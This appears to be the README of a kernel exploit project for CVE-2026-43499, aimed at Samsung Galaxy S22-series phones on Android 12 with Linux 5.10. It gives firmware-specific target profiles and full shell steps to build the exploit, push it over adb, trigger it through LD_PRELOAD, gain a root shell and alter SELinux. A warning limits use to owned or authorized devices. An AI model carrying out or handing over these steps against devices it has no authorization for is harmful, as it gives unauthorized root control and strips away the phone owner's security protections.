# IonStack (CVE-2026-43499) — Samsung 5.10

Samsung Android 12 / Linux 5.10 kernel port for **Qualcomm** and **Exynos** devices. Originally developed for the Galaxy S22 Ultra; the Galaxy S22 `SM-S901E` port on `S901EXXSAEXF8` is verified with `uid=0`.

> **Warning:** Use only on devices you own or are authorized to test. The race stage is unreliable and may cause a kernel panic. Root access and the SELinux change last only until reboot.

## Targets

Preconfigured profiles are in [`src/targets/`](src/targets/). Select the profile matching your **exact firmware build**; kernel offsets and structure layouts are not interchangeable.

- [Galaxy S22 SM-S901E port](PORT-S901EXXSAEXF8.md)
- [Galaxy S22+ SM-S906E port](PORT-S906EXXSEGZE3.md)

## Build

Install Android NDK r27+ and set `ANDROID_NDK_HOME`, then run:

```sh
export TARGET=S901EXXSAEXF8  # Change to your target
make PROJECT="$TARGET" clean preload root-helper
```

Binaries are written to `build/<TARGET>/bin/`: `cve-2026-43499`, `cve-2026-43499-root`, and `cve-exp32` or `cve-exp64`.

## Deploy and run

```sh
for f in build/"$TARGET"/bin/*; do
  adb push "$f" /data/local/tmp/
done
adb shell 'chmod 755 /data/local/tmp/cve-*'
adb shell 'LD_PRELOAD=/data/local/tmp/cve-2026-43499 sh'
adb shell "/data/local/tmp/cve-2026-43499-root -c 'id'"
```

A successful run starts the root helper. For an interactive root shell:

```sh
adb shell /data/local/tmp/cve-2026-43499-root
```

For better reliability, reboot first, close background apps, and leave the device idle while it runs.

## KernelSU-Next

Optionally install the [KernelSU-Next Manager and matching Android 12 5.10 module](https://github.com/sarabpal-dev/KernelSU-Next/releases/tag/v3.4.0), then load the module through the root helper. The late-loaded module does not survive reboot.

## Credits

Based on [NebuSec/CyberMeowfia](https://github.com/NebuSec/CyberMeowfia) and [BuSung-dev/CVE-2026-43499-S25U](https://github.com/BuSung-dev/CVE-2026-43499-S25U). Thanks to [F-19-F/IonStackQuest3](https://github.com/F-19-F/IonStackQuest3).

Licensed under Apache 2.0; see [LICENSE](LICENSE) and [NOTICE](NOTICE).
